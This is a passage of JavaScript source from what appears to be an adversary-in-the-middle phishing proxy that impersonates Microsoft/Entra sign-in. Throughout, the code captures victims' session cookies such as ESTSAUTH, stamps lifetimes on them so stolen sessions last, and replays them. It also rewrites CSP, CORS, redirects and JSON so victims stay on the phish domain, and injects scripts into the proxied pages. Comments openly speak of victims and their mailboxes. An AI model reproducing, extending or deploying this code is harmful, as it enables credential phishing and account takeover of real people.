      if (isAadHost(origHost) || /(^|\.)(live|microsoft)\.com$/.test(String(origHost))) {
        const nm = (v) => {
          const s = String(v);
          const name = s.split('=')[0];
          const tail = /NAP=|MSPRequ=|MSPAuth=/.test(s) ? ('<' + s.slice(s.indexOf(';')) + '>') : '';
          return name + '[' + (/;\s*domain=([^;]+)/i.exec(s) || [, '-'])[1] + ']' + tail;
        };
        console.log('[ckset] up=' + values.map(nm).join(',') + ' ours=' + stored.map((c) => c.name + '[' + (c.domain || '-') + ']').join(','));
      }
      headers['set-cookie'] = stored.length ? stored.map((c) => {
        // Microsoft re-sets its session cookies without an expiry, so the browser
        // stores them as session cookies and drops them when the tab closes -
        // which made every replay die with the tab no matter how long we planted
        // for. Stamp a lifetime on upstream cookies that carry none.
        if (!c.expires && !(c.maxAge > 0)) c.expires = Date.now() + this.cookieLifetimeMs;
        return this.persistCookie(c.raw);
      }) : [];
      if (headers['set-cookie'].length === 0) delete headers['set-cookie'];

      // Snapshot now, not at request time: this is the moment ESTSAUTH lands.
      const status = upRes.statusCode;
      if (stored.length && (status < 400)) {
        try {
          // A keepalive walk writes its own reason: the cookies are renewed but the
          // capture did not happen now, so the UI must not date the capture to it.
          this.snapshotSession(ctx.sessionId, phishlet, record.keepalive ? 'keepalive' : 'response-cookies');
        } catch (err) {
          this.log('capture:snapshot-error', { message: err.message });
        }
      }
    }

    // Top the replay tab's copy back up from the current jar. Throttled, and an
    // upstream Set-Cookie for the same name wins (it is fresher than the
    // snapshot). Skip the injector's own first hop: it plants the whole jar.
    if (this.resyncMs && ctx.sessionId && !ctx.keepCookies && upRes.statusCode < 400 && this.isReplay(ctx.sessionId)) {
      const last = this.resyncAt.get(ctx.sessionId) || 0;
      if (Date.now() - last >= this.resyncMs && this.resyncCookies) {
        try {
          const upstreamSet = new Set(([].concat(headers['set-cookie'] || []))
            .map((s) => String(s).split('=')[0].trim()));
          const skip = this.resyncSkip ? this.resyncSkip(ctx.sessionId) : null;
          const extra = this.resyncCookies(ctx.sessionId, host)
            .filter((s) => !upstreamSet.has(String(s).split('=')[0].trim()))
            .filter((s) => !skip || !skip.test(String(s).split('=')[0].trim()));
          if (extra.length) {
            headers['set-cookie'] = [].concat(headers['set-cookie'] || [], extra);
            this.resyncAt.set(ctx.sessionId, Date.now());
            if (this.resyncAt.size > 5000) this.resyncAt.delete(this.resyncAt.keys().next().value);
          }
        } catch (err) { /* resync is best-effort */ }
      }
    }

    // jar does not define (see export.js `__keep`). Host-only cookies included:
    // this runs on the target host, so it cleans the app-session leftovers from an
    // earlier replay that would otherwise re-open the previous victim's mailbox.
    if (ctx.keepCookies && ctx.keepCookies.length) {
      const keep = new Set(ctx.keepCookies);
      const incoming = [...new Set(parseCookieHeader((ctx.req && ctx.req.headers.cookie) || '').map((c) => c.name))];
      const p0 = String(ctx.path || '/').split('?')[0];
      const i = p0.lastIndexOf('/');
      const dir = i > 0 ? p0.slice(0, i) : '';
      const base = phishlet.baseDomain;
      const dels = [];
      for (const n of incoming) {
        if (!n || keep.has(n) || /^__sable_/.test(n) || !/^[A-Za-z0-9_.\-]+$/.test(n)) continue;
        const exp = `${n}=; Max-Age=0; Expires=Thu, 01 Jan 1970 00:00:00 GMT; Secure`;
        dels.push(`${exp}; Path=/`);
        // A `__Host-` cookie must stay host-only; a Domain on the delete makes the
        // browser ignore it and the previous account keeps its picker tile.
        if (base && !/^__Host-/.test(n)) dels.push(`${exp}; Path=/; Domain=${base}`);
        if (dir && dir !== '/') dels.push(`${exp}; Path=${dir}`);
      }
      if (dels.length) headers['set-cookie'] = dels.concat([].concat(headers['set-cookie'] || []));
    }

    if (headers.location) {
      const before = headers.location;
      this.noteAuthSignal(phishlet, ctx, record, before);
      headers.location = this.rewriteLocation(headers.location, phishlet, host);
      if (isAadHost(origHost) || process.env.SABLE_DEBUG_REDIRECT) {
        console.log(`[redir] ${new Date().toISOString()} ${origHost} ${String(before).slice(0, 170)} => ${String(headers.location).slice(0, 170)}`);
      }
    }

    // A page's CSP names the real IdP hosts; add ours so rewritten fetches are
    // allowed (see addSelfToCsp).
    if (headers['content-security-policy']) {
      headers['content-security-policy'] = addSelfToCsp(headers['content-security-policy'], phishlet.baseDomain, phishlet.hostMap && phishlet.hostMap.port, phishlet);
    }

    // CORS: the browser now sends an Origin of our phish host, but upstream
    // answers with its own origin. Reflect the caller's Origin instead of
    // inventing one - the literal string 'null' means the "null origin", which
    // matches almost nothing and silently broke every cross-host XHR.
    //
    // An upstream `Access-Control-Allow-Origin: *` is NOT enough when the caller
    // fetched with `credentials: 'include'` (MSAL always does): the browser
    // rejects `*` for credentialed requests. So whenever a real Origin is
    // present we echo it AND assert credentials, or the fetch is CORS-blocked
    // and the script sees an empty body ("Unexpected end of JSON input").
    const origin = ctx.req && ctx.req.headers ? ctx.req.headers.origin : '';
    if (origin && origin !== 'null') {
      // A request with an Origin is a cross-origin (CORS) request. Answer it as
      // allowed with credentials no matter what upstream said: upstream often
      // omits CORS entirely on endpoints MSAL calls cross-subdomain, and a
      // credentialed fetch rejects anything but the exact origin.
      headers['access-control-allow-origin'] = origin;
      headers['access-control-allow-credentials'] = 'true';
      headers.vary = headers.vary ? `${headers.vary}, Origin` : 'Origin';
    } else if (headers['access-control-allow-origin']) {
      headers['access-control-allow-origin'] = '*';
    }

    const contentType = String(headers['content-type'] || '').toLowerCase();
    const isHtml = contentType.includes('text/html') || contentType.includes('application/xhtml');
    const isCss = contentType.includes('text/css');
    const isJs = /javascript|ecmascript/.test(contentType);
    // JSON and other non-HTML text too: Entra's GetCredentialType answers with
    // `AcmaProperties.SignInUrl: https://login.microsoft.com/common/bridge/fido?...`
    // and the client navigates there. Left unrewritten, the account-picker /
    // passkey branch bounces the victim off the phish domain onto the real host.
    const isJson = contentType.includes('json');
    const isPlainText = contentType.startsWith('text/') && !isHtml;
    const isText = isHtml || isCss || isJs || isJson || isPlainText;
    if (ctx.shellPendingKey && !isHtml) this.failShell(ctx.shellPendingKey);

    // Capture the rewritten shell for the cache (see forward). The capture wraps
    // the already-rewritten writes, so the cached copy is exactly what the
    // browser would have received.
    if (ctx && ctx.shellKey && upRes.statusCode === 200 && isHtml) {
      const shellChunks = [];
      const shellWrite = res.write.bind(res);
      const shellEnd = res.end.bind(res);
      res.write = (c, ...a) => {
        try { if (ArrayBuffer.isView(c)) shellChunks.push(Buffer.from(c)); } catch (e) { /* */ }
        return shellWrite(c, ...a);
      };
      res.end = (c, ...a) => {
        try { if (c && ArrayBuffer.isView(c)) shellChunks.push(Buffer.from(c)); } catch (e) { /* */ }
        try { this.rememberShell(ctx.shellKey, Buffer.concat(shellChunks), headers['content-type']); } catch (e) { /* */ }
        return shellEnd(c, ...a);
      };
    }

    // Upstream sometimes omits Content-Type entirely — e.g. AAD/portal
    // `/Prefetch/Prefetch.aspx` is a bare `404` with `Content-Length: 0` and
    // `X-Content-Type-Options: nosniff`. With sniffing disabled and no type,
    // WebKit cannot classify it and offers a DOWNLOAD for what is really an
    // empty (iframe) document — the "allow downloads?" prompt on Safari. Default
    // to HTML when upstream gave nothing; only when absent, so real binary types
    // are untouched. `isText` stays as computed so framing is unchanged.
    if (!contentType) headers['content-type'] = 'text/html; charset=utf-8';

    // Upstream almost always compresses. The rewriter needs decoded bytes, so
    // text responses get a decode stage and are re-framed as identity. Binary
    // responses are forwarded untouched, compression and all.
    const decoder = isText ? decoderFor(headers['content-encoding']) : null;
    const body = decoder ? upRes.pipe(decoder) : upRes;

    this.onRequest({
      ...record,
      upstreamStatus: upRes.statusCode,
      contentType
    });

    if (!isText) {
      // Binary/streamed payloads pass through byte-for-byte, so their framing
      // headers must pass through too. In particular Content-Encoding: we do NOT
      // decode here, and a browser that asked for gzip gets gzip bytes - drop
      // the header and it tries to read gzip as PNG/SVG and renders nothing.
      for (const [k, v] of Object.entries(headers)) {
        try {
          res.setHeader(k, v);
        } catch (err) {
          // Invalid header from upstream: skip it rather than kill the socket.
        }
      }
      let bytes = 0;
      body.on('data', (c) => {
        bytes += c.length;
        if (!res.write(c)) body.pause();
      });
      res.on('drain', () => body.resume());
      body.on('end', () => {
        record.bytes = bytes;
        res.end();
      });
      body.on('error', () => {
        try {
          res.end();
        } catch (err) {
          /* socket already gone */
        }
      });
      return;
    }

    // Text: strip framing headers (we re-frame), keep the rest.
    delete headers['content-length'];
    delete headers['content-encoding'];
    delete headers.etag;
    delete headers['last-modified'];
    headers['content-type'] = isHtml
      ? (contentType.includes('charset') ? headers['content-type'] : `${headers['content-type']}; charset=utf-8`)
      : headers['content-type'];

    // `res` may already carry the proxy's own session cookie (set in
    // sessionFrom). Upstream Set-Cookie must be appended to it, not replace
    // it, or the browser loses the jar identity on the very first response.
    const sessionCookies = [].concat(res.getHeader('set-cookie') || []);

    for (const [k, v] of Object.entries(headers)) {
      try {
        res.setHeader(k, v);
      } catch (err) {
        // ignore invalid header
      }
    }

    if (sessionCookies.length) {
      const upstream = [].concat(headers['set-cookie'] || []);
      res.setHeader('set-cookie', [...sessionCookies, ...upstream]);
    }

    if (isCss || isJs || isJson || isPlainText) {
      // Whole-body rewrite: these need host substitution across the file, and
      // vendored bundles can reference hosts in string concatenations that a
      // tokenizer would split wide open.
      const chunks = [];
      body.on('data', (c) => chunks.push(c));
      body.on('end', () => {
        if (this.maybeRetryTruncated(upRes, ctx)) return;
        const text = Buffer.concat(chunks).toString('utf8');
        this.captureFromResponse(phishlet, upRes, headers, text, record, ctx);
        // React flight / RSC soft-nav (`text/x-component`) is row-structured:
        // `<id>:<tag><hexlen>,<content>`. A blind whole-body host rewrite grows
        // the content but leaves the hex prefix behind, the client's flight
        // reader consumes the stale length, the stream desyncs and it throws
        // React #412 ("Something went wrong"). Parse rows and recompute the
        // length the way `fixRscFlightHtml` does for the inline HTML copy.
        const rewritten = contentType.includes('x-component')
          ? fixFlightRows(text, phishlet.rewriteText)
          : phishlet.rewriteText(text);
        record.bytes = Buffer.byteLength(rewritten);
        res.end(Buffer.from(rewritten, 'utf8'));
      });
      body.on('error', () => {
        try {
          res.end();
        } catch (err) {
          /* socket already gone */
        }
      });
      return;
    }

    // HTML: buffer the whole document, then rewrite it in one pass.
    //
    // Next.js/React server-rendered (RSC) pages end with inline
    // `self.__next_f.push(...)` rows. The client's flight reader treats a partial
    // end as an incomplete stream and throws (React #412 — see the RSC reader's
    // `eg()`), so make the document atomic: it is small, and buffering also
    // removes a class of end-of-stream races the streaming path had.
    const chunks = [];
    body.on('data', (c) => chunks.push(c));
    body.on('error', () => { try { res.end(); } catch (err) { /* socket already gone */ } });
    body.on('end', () => {
      if (this.maybeRetryTruncated(upRes, ctx)) return;
      const text = Buffer.concat(chunks).toString('utf8');
      this.captureFromResponse(phishlet, upRes, headers, text, record, ctx);
      this.noteAuthSignal(phishlet, ctx, record, text);
      const cspHeader = String(headers['content-security-policy'] || '');
      const injectNonce = (/'nonce-([^']+)'/.exec(cspHeader) || [])[1] || '';
      let out = text;
      try {
        // Fix the RSC flight stream first: the row lengths must be recomputed
        // while each length-prefixed row's declared length still matches its
        // (upstream) content. The host rewrite inside `rewriteHtml` is
        // idempotent, so the flight rows are already-safe to pass through it.
        const flightFixed = fixRscFlightHtml(text, phishlet.rewriteText);
        out = rewriteHtml(flightFixed, {
          hostMap: phishlet.hostMap,
          policy: phishlet.rewritePolicy,
          injectJs: (phishlet.injectJs || '') +
            this.docHopScript(ctx, phishlet, host) +
            (ctx.sessionId && this.isReplay && this.isReplay(ctx.sessionId) ? this.healScript(phishlet, host) : '') +
            (this.resyncMs && ctx.sessionId && this.isReplay(ctx.sessionId) ? this.resyncScript() : ''),
          injectNonce,
          baseHref: `https://${host}/`
        });
      } catch (err) {
        this.log('rewrite:html-error', { message: err.message });
      }
      record.bytes = Buffer.byteLength(out);
      res.end(Buffer.from(out, 'utf8'));
    });
  }
}

// Build the runtime shape the proxy expects out of a raw phishlet document.
function compilePhishlet(doc, options = {}) {
  // The runtime base domain comes from the first-run wizard (options), falling
  // back to the YAML default. This is deliberate: an operator who types a
  // domain into the wizard expects every phish host to rename accordingly
  // without hand-editing three YAML files. The YAML value remains the
  // documented default and is what a bare compilePhishlet(doc) yields.
  const baseDomain = options.baseDomain || doc.base_domain || 'sable.test';
  const hosts = (doc.proxy_hosts || []).map((h) => ({
    orig_sub: h.orig_sub || '',
    phish_sub: h.phish_sub || '',
    domain: h.domain,
    landing: h.landing || '/',
    rewrite_policy: h.rewrite_policy || {}
  }));
  const hostMap = buildHostMap(hosts, baseDomain);
  // The app's HTTPS port rides on the map so every rewritten URL to one of our
  // hosts carries it. Without this, absolute redirects/links come back as
  // `https://<host>/...`, the browser dials 443, and - when the proxy is on a
  // nonstandard port - the connection is refused.
  hostMap.port = Number.isFinite(options.httpsPort) ? Number(options.httpsPort) : undefined;
  const policy = Object.assign({
    strip_integrity: true,
    rewrite_js: true,
    rewrite_css: true,
    strip_csp_meta: false,
    inject_base: false
  }, doc.rewrite_policy || {});

  const replaceHosts = buildTextReplacer(hostMap);

  return {
    name: doc.name,
    baseDomain,
    apexOwner: !!doc.apex_owner,
    hosts,
    hostMap,
    domains: [...new Set(hosts.map((h) => h.domain))],
    rewritePolicy: policy,
    injectJs: doc.inject_js || '',
    authUrls: doc.auth_urls || [],
    credentialKeys: doc.credential_keys || {},
    capture: doc.capture || [],
    cloak: doc.cloak || {},
    liveTarget: doc.live_target || '',
    // Where each captured cookie belongs on the real site, matched by name, for
    // records that lost their own scope. Replay-only.
    replayHosts: (doc.replay_hosts || []).map((r) => ({
      test: new RegExp(r.match, 'i'),
      host: r.host ? String(r.host).toLowerCase() : '',
      domain: r.domain ? String(r.domain).toLowerCase().replace(/^\./, '') : ''
    })),
    // A personal (MSA/outlook.com) impersonation: the flow is pinned to the
    // consumers authority even for a first-time visitor, so it stays on our
    // host instead of hopping to the real login.live.com.
    personal: !!doc.personal,
    // Opt-in: keep a cookie Domain that names the origin host on the matching
    // phish host instead of collapsing it onto the apex. Defaults off so
    // Microsoft's scope is byte-identical to before (D-something).
    hostCookieScope: !!doc.host_cookie_scope,
    rewriteText: replaceHosts
  };
}

module.exports = {
  ProxyServer,
  compilePhishlet,
  resolveUpstream,
  lureRoute,
  CONNECT_ALIAS,
  stripPort,
  internalUrl,
  parseCookies,
  isNavigationRequest,
  isRootLandingRequest,
  carrySsoReload,
  decodePrefill,
  readPrefill,
  withPrefill,
  foldAuthorityTenant,
  rewriteAuthorityPath,
  authorityMode,
  consumerAuthorityPath,
  rewriteConsumerRedirect,
  DEFAULT_USER_AGENT,
  addSelfToCsp,
  isOwnCookie
};



